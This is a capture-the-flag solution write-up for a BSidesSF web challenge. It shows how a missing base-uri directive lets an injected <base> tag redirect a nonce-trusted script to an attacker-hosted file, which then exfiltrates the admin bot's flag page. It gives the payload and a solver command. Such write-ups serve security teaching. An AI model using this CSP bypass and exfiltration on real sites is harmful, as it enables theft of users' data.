# web-tutorial-2 Solution

The sink is [`/xss-two-result`](../challenge/templates/xss-two-result.html). It reflects attacker HTML and then appends a nonce-bearing relative script tag:

```html
<script nonce="..." src="test.js"></script>
```

Inline script injection is blocked by CSP, but the policy does not set `base-uri`. Injecting a `<base>` tag lets us rewrite where that trusted relative `test.js` resolves:

```html
<base href=(your-JS)>
```

The hosted [`test.js`](./test.js) reads `/xss-two-flag` in the admin browser and exfiltrates the response to an attacker endpoint. 


## Automated solve

Run:

```bash
python3 solution.py <challenge-url>
```

Example:

```bash
python3 solution.py https://web-tutorial-2-9fec29fc.challenges.bsidessf.net/
```

The solver:

1. Submits `<base href=(your-js_>` to `/xss-two-result`.
2. Waits for the admin bot to load the hosted `test.js`.
3. Gets the flag sent to the attacker endpoint. 



## Manual solve

Submit this payload:

```html
<base href=(your-js_>
```

When the admin loads the page, the browser resolves the trusted `test.js` tag against that base URL instead of the challenge origin.
